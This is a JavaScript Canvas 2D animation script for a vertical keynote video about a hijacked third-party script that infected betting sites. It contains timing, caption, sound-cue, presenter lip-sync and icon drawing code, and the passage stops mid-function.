// One hijacked script, 178 sites — Dark Tech Keynote (vertical 1080x1920). Pure Canvas 2D.
// Contract: window.render(t), window.DUR, window.READY, window.EV (sound events for tools/mix.py).
// Layout: top strip (y 90-150) · stage diagrams (y 180-1290) · presenter tile + caption toast (y 1318-1650).
(function () {
  const W = 1080, H = 1920;
  const cv = document.getElementById("c");
  const ctx = cv.getContext("2d");

  // ---------- palette: cool neutral ladder, one accent, a problem red ----------
  const C = {
    stage: "#07080B", s1: "#101217", s2: "#151821", s3: "#1B1F2B", s4: "#232838",
    border: "rgba(255,255,255,0.09)", hi: "rgba(255,255,255,0.07)", line: "rgba(255,255,255,0.16)",
    t1: "#F2F4F8", t2: "#9AA1AF", t3: "#5D6472",
    acc: "#FF7A1A", accGlow: "rgba(255,122,26,0.45)", accDim: "rgba(255,122,26,0.14)",
    red: "#FF4E5B", redGlow: "rgba(255,78,91,0.45)", redDim: "rgba(255,78,91,0.14)",
    ok: "#5FBF8B"
  };
  const F = {
    ui: (w, px) => `${w} ${px}px Inter, "Helvetica Neue", Arial, sans-serif`,
    num: (px) => `600 ${px}px "Inter Tight", Inter, Arial, sans-serif`,
    mono: (w, px) => `${w} ${px}px "JetBrains Mono", ui-monospace, Menlo, monospace`
  };

  // ---------- math ----------
  const clamp = (x, a = 0, b = 1) => Math.max(a, Math.min(b, x));
  const lerp = (a, b, k) => a + (b - a) * k;
  const seg = (t, a, b) => clamp((t - a) / (b - a));
  const backOut = (x, s = 1.3) => { x = clamp(x); const c = s + 1; return 1 + c * Math.pow(x - 1, 3) + s * Math.pow(x - 1, 2); };
  const expOut = (x) => (x >= 1 ? 1 : 1 - Math.pow(2, -10 * clamp(x)));
  const inOut = (x) => { x = clamp(x); return x < 0.5 ? 4 * x * x * x : 1 - Math.pow(-2 * x + 2, 3) / 2; };
  const rnd = (i) => { const s = Math.sin(i * 127.1 + 311.7) * 43758.5453; return s - Math.floor(s); };

  // ---------- timeline from script + real word timings ----------
  const WPS = 2.4, GAP = 0.8, LEAD = 0.6;
  const lines = window.LINES.map((raw, i) => {
    let inKey = false;
    const words = raw.split(/\s+/).map((tk) => {
      const open = tk.startsWith("*"), close = /\*[.,:?!]*$/.test(tk) && tk.includes("*", open ? 1 : 0);
      if (open) inKey = true;
      const w = { w: tk.replace(/\*/g, ""), key: inKey };
      if (close) inKey = false;
      return w;
    });
    return { i, words };
  });
  let tt0 = LEAD;
  lines.forEach((L, li) => {
    const real = window.WORDS && window.WORDS[li];
    if (real) {
      L.words.forEach((w, k) => { w.t0 = real[k].t0; w.t1 = real[k].t1; });
      L.t0 = L.words[0].t0; L.t1 = L.words[L.words.length - 1].t1;
    } else {
      L.t0 = tt0;
      const weights = L.words.map((w) => 0.55 + w.w.length * 0.075 + (/[.,:?!]$/.test(w.w) ? 0.25 : 0));
      const total = L.words.length / WPS, sum = weights.reduce((a, b) => a + b, 0);
      let c = tt0;
      L.words.forEach((w, k) => { w.t0 = c; c += (weights[k] / sum) * total; w.t1 = c - 0.04; });
      L.t1 = c; tt0 = c + GAP;
    }
    L.d = L.t1 - L.t0;
  });
  const DUR = window.VO_DUR || lines[lines.length - 1].t1 + 2.6;
  window.DUR = DUR;
  window.LINE_T = lines.map((l) => [l.t0, l.t1]);
  // time of the first word in line i matching a prefix (falls back to a fraction of the line)
  const wt = (i, word, frac = 0.5) => { const w = lines[i].words.find((x) => x.w.toLowerCase().startsWith(word.toLowerCase())); return w ? w.t0 : lines[i].t0 + lines[i].d * frac; };

  // caption chunks: <= 4 words / 22 chars, break after punctuation
  lines.forEach((L) => {
    L.chunks = []; let cur = [];
    L.words.forEach((w, k) => {
      cur.push(w);
      const chars = cur.map((x) => x.w).join(" ").length;
      if (/[.,:?!]$/.test(w.w) || cur.length >= 4 || chars >= 20 || k === L.words.length - 1) { L.chunks.push(cur); cur = []; }
    });
  });
  window.CUES = () => lines.flatMap((l) => l.chunks.map((c, k) => ({ t0: c[0].t0, t1: k < l.chunks.length - 1 ? l.chunks[k + 1][0].t0 : l.t1 + 0.6, text: c.map((w) => w.w).join(" ") })));

  // scene k covers line k
  const SCN = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11];
  const sceneStart = (k) => (k === 0 ? 0 : lines[k].t0 - 0.3);
  const sceneEnd = (k) => { const n = SCN.indexOf(k); return n < SCN.length - 1 ? sceneStart(SCN[n + 1]) : DUR; };

  // ---------- cue times (shared by picture and sound) ----------
  const Q = {};
  Q.script = wt(0, "script", 0.1); Q.n178 = wt(0, "178", 0.25); Q.nov = wt(0, "November", 0.5); Q.served = wt(0, "served", 0.75); Q.malware = wt(0, "malware", 0.85);
  Q.list = wt(1, "list", 0.1); Q.betting = wt(1, "betting", 0.3); Q.b1 = wt(1, "Betsson", 0.5); Q.b2 = wt(1, "PokerStars", 0.6); Q.b3 = wt(1, "Tombola", 0.75); Q.b4 = wt(1, "Betfred", 0.9);
  Q.weren = wt(2, "weren't", 0.15); Q.rode = wt(2, "rode", 0.4); Q.opt = wt(2, "Optimizely", 0.55); Q.testing = wt(2, "testing", 0.7); Q.load = wt(2, "load", 0.85);
  Q.says = wt(3, "says", 0.15); Q.attacker = wt(3, "attacker", 0.35); Q.exploited = wt(3, "exploited", 0.5); Q.flaw = wt(3, "flaw", 0.7); Q.signup = wt(3, "signup", 0.9);
  Q.wrote = wt(4, "wrote", 0.2); Q.custom = wt(4, "custom", 0.4); Q.visitors = wt(4, "Visitors", 0.6); Q.straight = wt(4, "straight", 0.7); Q.servers = wt(4, "servers", 0.95);
  Q.what = wt(5, "what", 0.2); Q.actually = wt(5, "actually", 0.7);
  Q.first = wt(6, "First", 0.05); Q.swapped = wt(6, "swapped", 0.25); Q.wallet = wt(6, "wallet", 0.45); Q.attk = wt(6, "attacker's", 0.85);
  Q.second = wt(7, "Second", 0.05); Q.skim = wt(7, "skimmed", 0.2); Q.cardn = wt(7, "card", 0.3); Q.expiry = wt(7, "expiry", 0.5); Q.sec = wt(7, "security", 0.7); Q.forms = wt(7, "forms", 0.95);
  Q.older = wt(8, "older", 0.15); Q.iph = wt(8, "iPhones", 0.25); Q.kits = wt(8, "kits", 0.45); Q.though = wt(8, "though", 0.6); Q.succ = wt(8, "succeeded", 0.95);
  Q.checked = wt(9, "checked", 0.2); Q.n1611 = wt(9, "1,611", 0.35); Q.n188 = wt(9, "188", 0.7); Q.infected = wt(9, "infected", 0.9);
  Q.vuln = wt(10, "vulnerability", 0.15); Q.fixed = wt(10, "fixed", 0.25); Q.gone = wt(10, "gone", 0.4); Q.evening = wt(10, "evening", 0.55); Q.seven = wt(10, "seven", 0.7); Q.reached = wt(10, "reached", 0.9);
  Q.lesson = wt(11, "lesson", 0.05); Q.third = wt(11, "third-party", 0.15); Q.power = wt(11, "power", 0.35); Q.cashier = wt(11, "cashier", 0.5); Q.lock = wt(11, "Lock", 0.7); Q.changes = wt(11, "changes", 0.95);
  Q.end = lines[11].t1 + 0.4;

  // ---------- sound events for the mix ----------
  const EV = [];
  const ev = (t, type, extra = {}) => EV.push({ t: +t.toFixed(3), type, ...extra });
  SCN.forEach((k) => { if (k && k !== 5 && k !== 11) ev(sceneStart(k), "whoosh"); });
  ev(Q.script, "pop"); ev(Q.n178 - 0.2, "rise", { dur: 0.7 }); for (let i = 0; i < 6; i++) ev(Q.n178 + i * 0.1, "tick"); ev(Q.n178 + 0.6, "hit"); ev(Q.nov, "stamp"); ev(Q.malware, "alarm", { dur: 0.6 });
  ev(Q.betting, "pop"); ev(Q.b1, "stamp"); ev(Q.b2, "stamp"); ev(Q.b3, "stamp"); ev(Q.b4, "stamp");
  ev(Q.weren, "chime"); ev(Q.rode, "pop"); ev(Q.opt, "snap"); ev(Q.testing, "tick"); ev(Q.load, "drain");
  ev(Q.attacker, "pop"); ev(Q.exploited, "snap"); ev(Q.flaw, "alert"); ev(Q.signup + 0.3, "lock");
  ev(Q.wrote, "grains", { dur: 1.4 }); ev(Q.custom, "alert"); ev(Q.visitors, "rise", { dur: 0.6 }); ev(Q.servers, "hit");
  ev(lines[5].t0 - 0.6, "freeze", { dur: 0.8 }); ev(Q.what, "pop"); ev(Q.actually, "hit");
  ev(Q.swapped, "snap"); for (let i = 0; i < 6; i++) ev(Q.swapped + 0.1 + i * 0.07, "tick"); ev(Q.attk, "alert");
  ev(Q.cardn, "tick"); ev(Q.expiry, "tick"); ev(Q.sec, "tick"); ev(Q.forms, "drain");
  ev(Q.iph, "pop"); ev(Q.kits, "alarm", { dur: 0.5 }); ev(Q.though, "lock"); ev(Q.succ, "chime");
  ev(Q.n1611 - 0.2, "grains", { dur: 1.2 }); ev(Q.n188, "hit"); ev(Q.infected, "alert");
  ev(Q.fixed, "stamp"); ev(Q.gone, "chime"); ev(Q.seven - 0.3, "rise", { dur: 0.6 }); ev(Q.seven + 0.4, "hit");
  ev(lines[11].t0 - 0.6, "freeze", { dur: 0.8 }); ev(Q.lesson, "hit"); ev(Q.power, "alert"); ev(Q.cashier, "pop"); ev(Q.lock, "lock"); ev(Q.changes, "chime"); ev(Q.end, "chord");
  window.EV = EV.sort((a, b) => a.t - b.t);
  window.SCENES = SCN.map((k) => ({ k, t0: +sceneStart(k).toFixed(3), t1: +sceneEnd(k).toFixed(3) }));

  // ---------- presenter cutout ----------
  let presenter = null;
  const img = new Image();
  img.onload = () => {
    const oc = document.createElement("canvas");
    oc.width = img.width; oc.height = img.height;
    const o = oc.getContext("2d");
    o.drawImage(img, 0, 0);
    const d = o.getImageData(0, 0, oc.width, oc.height), p = d.data, w = oc.width, h = oc.height;
    const seen = new Uint8Array(w * h), stack = [];
    const isBg = (i) => p[i * 4] > 226 && p[i * 4 + 1] > 226 && p[i * 4 + 2] > 226;
    for (let x = 0; x < w; x++) stack.push(x);
    for (let y = 0; y < h; y++) { stack.push(y * w); stack.push(y * w + w - 1); }
    while (stack.length) {
      const i = stack.pop();
      if (seen[i] || !isBg(i)) continue;
      seen[i] = 1;
      const x = i % w, y = (i / w) | 0;
      if (x > 0) stack.push(i - 1); if (x < w - 1) stack.push(i + 1);
      if (y > 0) stack.push(i - w); if (y < h - 1) stack.push(i + w);
    }
    for (let i = 0; i < w * h; i++) if (seen[i]) p[i * 4 + 3] = 0;
    o.putImageData(d, 0, 0);
    presenter = oc;
  };
  img.src = window.PRESENTER_SRC;

  // ---------- drawing kit ----------
  function rr(x, y, w, h, r) { ctx.beginPath(); ctx.roundRect(x, y, w, h, r); }
  function bg() {
    ctx.fillStyle = C.stage; ctx.fillRect(0, 0, W, H);
    let g = ctx.createRadialGradient(540, 520, 0, 540, 520, 1150);
    g.addColorStop(0, "rgba(120,140,200,0.13)"); g.addColorStop(1, "rgba(120,140,200,0)");
    ctx.fillStyle = g; ctx.fillRect(0, 0, W, H);
    g = ctx.createRadialGradient(880, 1250, 0, 880, 1250, 700);
    g.addColorStop(0, "rgba(90,120,255,0.06)"); g.addColorStop(1, "rgba(90,120,255,0)");
    ctx.fillStyle = g; ctx.fillRect(0, 0, W, H);
    for (let x = 0, k = 0; x <= W; x += 48, k++) { ctx.fillStyle = k % 4 ? "rgba(255,255,255,0.026)" : "rgba(255,255,255,0.05)"; ctx.fillRect(x, 0, 1, H); }
    for (let y = 0, k = 0; y <= H; y += 48, k++) { ctx.fillStyle = k % 4 ? "rgba(255,255,255,0.026)" : "rgba(255,255,255,0.05)"; ctx.fillRect(0, y, W, 1); }
  }
  function vignette() {
    const g = ctx.createRadialGradient(540, 860, 420, 540, 960, 1300);
    g.addColorStop(0, "rgba(0,0,0,0)"); g.addColorStop(1, "rgba(0,0,0,0.55)");
    ctx.fillStyle = g; ctx.fillRect(0, 0, W, H);
  }
  function panel(x, y, w, h, r = 28, lvl = 1, a = 1, stroke = null) {
    ctx.save(); ctx.globalAlpha *= a;
    ctx.shadowColor = "rgba(0,0,0,0.55)"; ctx.shadowBlur = 40; ctx.shadowOffsetY = 18;
    rr(x, y, w, h, r); ctx.fillStyle = [C.s1, C.s2, C.s3, C.s4][lvl - 1]; ctx.fill();
    ctx.shadowColor = "transparent"; ctx.shadowBlur = 0; ctx.shadowOffsetY = 0;
    ctx.lineWidth = stroke ? 3 : 2; ctx.strokeStyle = stroke || C.border;
    if (stroke) { ctx.shadowColor = stroke === C.acc ? C.accGlow : C.redGlow; ctx.shadowBlur = 26; }
    ctx.stroke(); ctx.shadowBlur = 0;
    ctx.beginPath(); ctx.moveTo(x + r, y + 1.5); ctx.lineTo(x + w - r, y + 1.5); ctx.strokeStyle = C.hi; ctx.lineWidth = 2; ctx.stroke();
    ctx.restore();
  }
  function txt(s, x, y, font, color, align = "left", a = 1, track = 0) {
    ctx.save(); ctx.globalAlpha *= a; ctx.font = font; ctx.fillStyle = color; ctx.textAlign = align; ctx.textBaseline = "alphabetic";
    if (track) ctx.letterSpacing = track + "px";
    ctx.fillText(s, x, y); ctx.restore();
  }
  const label = (s, x, y, color = C.t3, a = 1, align = "left") => txt(s.toUpperCase(), x, y, F.mono(500, 24), color, align, a, 3);
  function chip(s, x, y, color, fill, a = 1, align = "left", px = 24) {
    ctx.save(); ctx.globalAlpha *= a; ctx.font = F.mono(500, px); ctx.letterSpacing = "1px";
    const w = ctx.measureText(s).width + 36, h = px + 22;
    const x0 = align === "center" ? x - w / 2 : x;
    rr(x0, y - h / 2, w, h, h / 2); ctx.fillStyle = fill; ctx.fill();
    ctx.fillStyle = color; ctx.textBaseline = "middle"; ctx.fillText(s, x0 + 18, y + 1);
    ctx.restore(); return w;
  }
  function glowText(s, x, y, font, color, glow, a = 1, align = "center") {
    ctx.save(); ctx.globalAlpha *= a; ctx.font = font; ctx.textAlign = align;
    ctx.shadowColor = glow; ctx.shadowBlur = 60; ctx.fillStyle = color; ctx.fillText(s, x, y);
    ctx.shadowBlur = 0; ctx.fillText(s, x, y); ctx.restore();
  }
  function scramble(final, k, seed) {
    let out = ""; const n = final.length;
    for (let i = 0; i < n; i++) {
      const ch = final[i];
      out += !/[0-9]/.test(ch) || k >= (i + 1) / n ? ch : "0123456789"[Math.floor(rnd(seed + i * 7 + Math.floor(k * 40)) * 10)];
    }
    return out;
  }
  const pop = (t, at, dur = 0.3) => backOut(seg(t, at, at + dur));
  function arrow(x1, y1, x2, y2, k, color = C.line, w = 4, head = true, dash = null) {
    if (k <= 0) return;
    const x = lerp(x1, x2, k), y = lerp(y1, y2, k);
    ctx.save(); ctx.strokeStyle = color; ctx.fillStyle = color; ctx.lineWidth = w; ctx.lineCap = "round";
    if (dash) ctx.setLineDash(dash);
    ctx.beginPath(); ctx.moveTo(x1, y1); ctx.lineTo(x, y); ctx.stroke(); ctx.setLineDash([]);
    if (head && k > 0.85) { const a = Math.atan2(y2 - y1, x2 - x1); ctx.beginPath(); ctx.moveTo(x, y); ctx.lineTo(x - 18 * Math.cos(a - 0.45), y - 18 * Math.sin(a - 0.45)); ctx.lineTo(x - 18 * Math.cos(a + 0.45), y - 18 * Math.sin(a + 0.45)); ctx.closePath(); ctx.fill(); }
    ctx.restore();
  }
  function dot(x, y, r, color, glow) { ctx.save(); ctx.beginPath(); ctx.arc(x, y, r, 0, 7); ctx.fillStyle = color; if (glow) { ctx.shadowColor = glow; ctx.shadowBlur = 18; } ctx.fill(); ctx.restore(); }
  // ---- icons (line drawings, s = scale) ----
  function icon(kind, cx, cy, s, color, a = 1) {
    ctx.save(); ctx.globalAlpha *= a; ctx.translate(cx, cy); ctx.scale(s, s);
    ctx.lineWidth = 5; ctx.strokeStyle = color; ctx.fillStyle = color; ctx.lineJoin = "round"; ctx.lineCap = "round";
    if (kind === "laptop") { rr(-70, -58, 140, 92, 10); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-96, 44); ctx.lineTo(96, 44); ctx.lineTo(84, 58); ctx.lineTo(-84, 58); ctx.closePath(); ctx.stroke(); }
    if (kind === "wallet") { rr(-62, -44, 124, 88, 14); ctx.stroke(); rr(18, -16, 52, 32, 10); ctx.stroke(); ctx.beginPath(); ctx.arc(36, 0, 5, 0, 7); ctx.fill(); }
    if (kind === "vault") { rr(-64, -64, 128, 128, 14); ctx.stroke(); ctx.beginPath(); ctx.arc(0, 0, 30, 0, 7); ctx.stroke(); for (let i = 0; i < 4; i++) { const a = i * Math.PI / 2 + 0.4; ctx.beginPath(); ctx.moveTo(Math.cos(a) * 12, Math.sin(a) * 12); ctx.lineTo(Math.cos(a) * 30, Math.sin(a) * 30); ctx.stroke(); } }
    if (kind === "box") { ctx.beginPath(); ctx.moveTo(0, -56); ctx.lineTo(52, -28); ctx.lineTo(52, 30); ctx.lineTo(0, 58); ctx.lineTo(-52, 30); ctx.lineTo(-52, -28); ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-52, -28); ctx.lineTo(0, 0); ctx.lineTo(52, -28); ctx.moveTo(0, 0); ctx.lineTo(0, 58); ctx.stroke(); }
    if (kind === "user") { ctx.beginPath(); ctx.arc(0, -20, 18, 0, 7); ctx.stroke(); ctx.beginPath(); ctx.arc(0, 34, 34, Math.PI * 1.05, Math.PI * 1.95); ctx.stroke(); }
    if (kind === "key") { ctx.beginPath(); ctx.arc(-26, 0, 18, 0, 7); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-8, 0); ctx.lineTo(40, 0); ctx.moveTo(26, 0); ctx.lineTo(26, 14); ctx.moveTo(38, 0); ctx.lineTo(38, 12); ctx.stroke(); }
    if (kind === "lock") { ctx.beginPath(); ctx.arc(0, -10, 16, Math.PI, 0); ctx.stroke(); rr(-24, -10, 48, 36, 7); ctx.fill(); }
    if (kind === "unlock") { ctx.beginPath(); ctx.arc(0, -10, 16, Math.PI, Math.PI * 1.9); ctx.stroke(); rr(-24, -10, 48, 36, 7); ctx.fill(); }
    if (kind === "code") { ctx.font = F.mono(500, 64); ctx.textAlign = "center"; ctx.textBaseline = "middle"; ctx.fillText("{ }", 0, 4); }
    if (kind === "drawer") { rr(-70, -40, 140, 80, 10); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-24, 0); ctx.lineTo(24, 0); ctx.stroke(); }
    if (kind === "shield") { ctx.beginPath(); ctx.moveTo(0, -56); ctx.lineTo(46, -38); ctx.lineTo(42, 14); ctx.quadraticCurveTo(30, 44, 0, 58); ctx.quadraticCurveTo(-30, 44, -42, 14); ctx.lineTo(-46, -38); ctx.closePath(); ctx.stroke(); }
    if (kind === "check") { ctx.lineWidth = 7; ctx.beginPath(); ctx.moveTo(-24, 0); ctx.lineTo(-6, 18); ctx.lineTo(26, -18); ctx.stroke(); }
    if (kind === "pen") { ctx.beginPath(); ctx.moveTo(-40, 40); ctx.lineTo(30, -30); ctx.lineTo(42, -18); ctx.lineTo(-28, 52); ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-50, 56); ctx.quadraticCurveTo(-10, 30, 20, 56); ctx.stroke(); }
    ctx.restore();
  }
  // node: rounded card with icon + title + sub
  function node(x, y, w, h, ic, title, sub, k, opts = {}) {
    if (k <= 0) return;
    ctx.save(); ctx.globalAlpha *= clamp(k * 1.4); ctx.translate(x + w / 2, y + h / 2); ctx.scale(lerp(0.86, 1, k), lerp(0.86, 1, k)); ctx.translate(-(x + w / 2), -(y + h / 2));
    panel(x, y, w, h, 26, opts.lvl || 2, 1, opts.stroke || null);
    icon(ic, x + 70, y + h / 2, opts.iconScale || 0.55, opts.iconColor || C.t1);
    txt(title, x + 136, y + h / 2 - (sub ? 6 : -14), F.ui(600, opts.titlePx || 40), opts.titleColor || C.t1);
    if (sub) txt(sub, x + 136, y + h / 2 + 38, F.mono(400, 24), opts.subColor || C.t3);
    ctx.restore();
  }
  // UI expand transition: content revealed inside a rounded rect growing from a source rect
  function expand(k, from, draw) {
    const e = expOut(k);
    if (e >= 0.999) { draw(); return; }
    ctx.save(); rr(lerp(from[0], 0, e), lerp(from[1], 0, e), lerp(from[2], W, e), lerp(from[3], H, e), lerp(28, 0, e)); ctx.clip(); draw(); ctx.restore();
  }

  // ---------- presenter tile (~19% of screen height) with lip-sync ----------
  const PT = { x: 48, y: 1318, w: 300, h: 330 };
  const CROP = { x: 130, y: 110, w: 600 }; // source crop (842x1264 coords): head + shoulders
  function mouthAt(t) {
    const M = window.MOUTH;
    if (!M) { for (const l of lines) for (const w of l.words) if (t >= w.t0 && t <= w.t1) return 0.35 + 0.45 * Math.abs(Math.sin((t - w.t0) * 19)); return 0; }
    const f = t * (window.MOUTH_FPS || 30), i = Math.floor(f), k = f - i;
    const a = M[Math.min(M.length - 1, Math.max(0, i))] || 0, b = M[Math.min(M.length - 1, i + 1)] || 0;
    return a + (b - a) * k;
  }
  function drawMouth(o) {
    o = clamp((o - 0.12) / 0.88);
    const Lx = 366 + o * 4, Ly = 467, Rx = 476 - o * 4, Ry = 459, topC = 461 - o * 3, apex = 479 + o * 17, botC = 2 * apex - (Ly + Ry) / 2;
    const shape = () => { ctx.beginPath(); ctx.moveTo(Lx, Ly); ctx.quadraticCurveTo(421, topC, Rx, Ry); ctx.quadraticCurveTo(423, botC, Lx, Ly); ctx.closePath(); };
    ctx.save(); ctx.filter = "blur(1.5px)"; ctx.beginPath(); ctx.ellipse(421, 471, 61, 16, -0.07, 0, Math.PI * 2); ctx.fillStyle = "#E0A880"; ctx.fill(); ctx.restore();
    shape(); ctx.fillStyle = "#3A1517"; ctx.fill();
    ctx.save(); shape(); ctx.clip();
    ctx.fillStyle = "#F3EFEA"; ctx.beginPath(); ctx.moveTo(Lx, Ly); ctx.quadraticCurveTo(421, topC, Rx, Ry); ctx.lineTo(Rx, Ry + 9); ctx.quadraticCurveTo(421, topC + 10, Lx, Ly + 9); ctx.closePath(); ctx.fill();
    if (o > 0.35) { ctx.fillStyle = "#B8545A"; ctx.beginPath(); ctx.ellipse(423, apex + 2, 30, 9 + o * 4, 0, 0, Math.PI * 2); ctx.fill(); }
    ctx.restore();
    ctx.lineCap = "round"; ctx.lineJoin = "round"; ctx.strokeStyle = "#1B1110";
    ctx.lineWidth = 4.2; ctx.beginPath(); ctx.moveTo(Lx - 4, Ly + 1); ctx.quadraticCurveTo(421, topC - 1, Rx + 4, Ry - 1); ctx.stroke();
    ctx.lineWidth = 2.6; ctx.beginPath(); ctx.moveTo(Rx, Ry); ctx.quadraticCurveTo(423, botC, Lx, Ly); ctx.stroke();
    ctx.strokeStyle = "rgba(150,80,60,0.35)"; ctx.lineWidth = 3; ctx.beginPath(); ctx.moveTo(402, apex + 9); ctx.quadraticCurveTo(422, apex + 13, 442, apex + 8); ctx.stroke();
  }
  function drawPresenter(t) {
    if (!presenter) return;
    const open = mouthAt(t);
    const e = backOut(seg(t, 0.1, 0.5));
    const { x, w, h } = PT, y = PT.y + (1 - e) * 60;
    ctx.save(); ctx.globalAlpha = clamp(e * 1.3);
    // tile
    ctx.shadowColor = "rgba(0,0,0,0.6)"; ctx.shadowBlur = 40; ctx.shadowOffsetY = 16;
    rr(x, y, w, h, 30); ctx.fillStyle = C.s2; ctx.fill(); ctx.shadowColor = "transparent";
    ctx.save(); rr(x, y, w, h, 30); ctx.clip();
    const g = ctx.createRadialGradient(x + w / 2, y + h * 0.42, 10, x + w / 2, y + h * 0.5, w * 0.75);
    g.addColorStop(0, "rgba(255,122,26,0.20)"); g.addColorStop(0.55, "rgba(90,120,255,0.08)"); g.addColorStop(1, "rgba(0,0,0,0)");
    ctx.fillStyle = g; ctx.fillRect(x, y, w, h);
    const s = w / CROP.w, bob = Math.sin(t * 1.7) * 3 - open * 4;
    ctx.translate(x - CROP.x * s, y - CROP.y * s + 8 + bob);
    ctx.translate(421 * s, 700 * s); ctx.rotate((Math.sin(t * 1.3) * 0.5 + open * 0.6) * Math.PI / 180); ctx.translate(-421 * s, -700 * s);
    ctx.scale(s, s);
    ctx.drawImage(presenter, 0, 0, 842, 1264);
    if (open > 0.12) drawMouth(open);
    ctx.restore();
    rr(x, y, w, h, 30); ctx.lineWidth = 2; ctx.strokeStyle = open > 0.15 ? `rgba(255,122,26,${0.25 + open * 0.35})` : C.border; ctx.stroke();
    ctx.restore();
  }

  // ---------- captions: toast beside the presenter, kit-style word reveal ----------
  const CAP = { x: 376, y: 1330, w: 564 };
  function captions(t) {
    let L = null;
    for (const l of lines) if (t >= l.t0 - 0.12 && t <= l.t1 + 0.6) L = l;
    if (!L) return;
    let ch = null;
    for (const c of L.chunks) if (t >= c[0].t0 - 0.12) ch = c;
    if (!ch) return;
    const enter = seg(t, ch[0].t0 - 0.12, ch[0].t0 + 0.06);
    const exit = ch === L.chunks[L.chunks.length - 1] ? seg(t, L.t1 + 0.35, L.t1 + 0.6) : 0;
    const a = enter * (1 - exit);
    if (a <= 0) return;
    ctx.save();
    let px = 50; ctx.font = F.ui(600, px);
    const maxW = CAP.w - 104, space = () => ctx.measureText(" ").width;
    // wrap into up to 2 lines, shrink font if a single word is too long
    let rows;
    for (;;) {
      rows = [[]]; let cw = 0;
      for (const w of ch) { const ww = ctx.measureText(w.w).width; if (cw > 0 && cw + space() + ww > maxW) { rows.push([]); cw = 0; } rows[rows.length - 1].push(w); cw += (cw ? space() : 0) + ww; }
      const widest = Math.max(...rows.map((r) => r.reduce((s, w, i) => s + ctx.measureText(w.w).width + (i ? space() : 0), 0)));
      if ((rows.length <= 2 && widest <= maxW) || px <= 34) break;
      px -= 2; ctx.font = F.ui(600, px);
    }
    const lh = px * 1.22, ph = 44 + rows.length * lh, x = CAP.x, y = CAP.y + (1 - backOut(enter)) * 12;
    ctx.globalAlpha = a;
    ctx.shadowColor = "rgba(0,0,0,0.6)"; ctx.shadowBlur = 40; ctx.shadowOffsetY = 14;
    rr(x, y, CAP.w, ph, 30); ctx.fillStyle = "rgba(20,23,31,0.92)"; ctx.fill();
    ctx.shadowColor = "transparent"; ctx.shadowBlur = 0; ctx.shadowOffsetY = 0;
    ctx.lineWidth = 2; ctx.strokeStyle = "rgba(255,255,255,0.12)"; ctx.stroke();
    // little tail pointing at the presenter
    ctx.beginPath(); ctx.moveTo(x + 2, y + 34); ctx.lineTo(x - 16, y + 46); ctx.lineTo(x + 2, y + 58); ctx.closePath(); ctx.fillStyle = "rgba(20,23,31,0.92)"; ctx.fill();
    const speaking = ch.some((w) => t >= w.t0 && t <= w.t1);
    dot(x + 38, y + 22 + lh / 2, 9 + (speaking ? Math.sin(t * 18) * 2 : 0), C.acc, speaking ? C.accGlow : null);
    ctx.textBaseline = "middle";
    rows.forEach((row, ri) => {
      let cx = x + 66;
      row.forEach((w) => {
        const on = t >= w.t0;
        ctx.fillStyle = on ? (w.key ? C.acc : C.t1) : C.t3;
        const p = on ? 1 - backOut(seg(t, w.t0, w.t0 + 0.18)) : 0;
        ctx.fillText(w.w, cx, y + 22 + lh * (ri + 0.5) + 2 + p * 6);
        cx += ctx.measureText(w.w).width + space();
      });
    });
    ctx.restore();
  }

  // extra line icons
  function icon2(kind, cx, cy, s, color, a = 1) {
    ctx.save(); ctx.globalAlpha *= a; ctx.translate(cx, cy); ctx.scale(s, s);
    ctx.lineWidth = 5; ctx.strokeStyle = color; ctx.fillStyle = color; ctx.lineJoin = "round"; ctx.lineCap = "round";
    if (kind === "server") { for (let i = 0; i < 3; i++) { rr(-70, -66 + i * 46, 140, 36, 8); ctx.stroke(); ctx.beginPath(); ctx.arc(-46, -48 + i * 46, 5, 0, 7); ctx.fill(); ctx.fillRect(10, -50 + i * 46, 40, 4); } }
    if (kind === "gear") { ctx.beginPath(); for (let i = 0; i < 16; i++) { const a = i * Math.PI / 8, r = i % 2 ? 40 : 54; ctx.lineTo(Math.cos(a) * r, Math.sin(a) * r); } ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.arc(0, 0, 16, 0, 7); ctx.stroke(); }
    if (kind === "mail") { rr(-70, -46, 140, 92, 10); ctx.stroke(); ctx.beginPath(); ctx.moveTo(-66, -40); ctx.lineTo(0, 8); ctx.lineTo(66, -40); ctx.stroke(); }
    if (kind === "doc") { ctx.beginPath(); ctx.moveTo(-40, -56); ctx.lineTo(18, -56); ctx.lineTo(40, -34); ctx.lineTo(40, 56); ctx.lineTo(-40, 56); ctx.closePath(); ctx.stroke(); for (let i = 0; i < 3; i++) ctx.fillRect(-24, -20 + i * 22, 48, 5); }
    if (kind === "phone") { rr(-46, -80, 92, 160, 16); ctx.stroke(); ctx.fillRect(-12, 62, 24, 5); }
    if (kind === "hood") { ctx.beginPath(); ctx.moveTo(-50, 56); ctx.quadraticCurveTo(-56, -40, 0, -58); ctx.quadraticCurveTo(56, -40, 50, 56); ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.ellipse(0, -6, 24, 30, 0, 0, 7); ctx.fill(); ctx.fillStyle = C.stage; ctx.fillRect(-14, -12, 10, 5); ctx.fillRect(4, -12, 10, 5); }
    if (kind === "x") { ctx.lineWidth = 8; ctx.beginPath(); ctx.moveTo(-22, -22); ctx.lineTo(22, 22); ctx.moveTo(22, -22); ctx.lineTo(-22, 22); ctx.stroke(); }
    ctx.restore();
  }
  // a dot travelling along a straight path, looping
  function packet(x1, y1, x2, y2, t, speed, color, glow, n = 3) {
    for (let i = 0; i < n; i++) { const k = ((t * speed) + i / n) % 1; dot(lerp(x1, x2, k), lerp(y1, y2, k), 9, color, glow); }
  }
  function stamp(s, x, y, color, k, rot = -0.12, px = 54) {
    if (k <= 0) return;
    const sc = lerp(1.8, 1, backOut(k));
    ctx.save(); ctx.globalAlpha *= clamp(k * 2); ctx.translate(x, y); ctx.rotate(rot); ctx.scale(sc, sc);
    ctx.font = F.mono(500, px); ctx.letterSpacing = "4px"; const w = ctx.measureText(s).width + 50;
    rr(-w / 2, -px * 0.85, w, px * 1.7, 14); ctx.lineWidth = 6; ctx.strokeStyle = color; ctx.stroke();
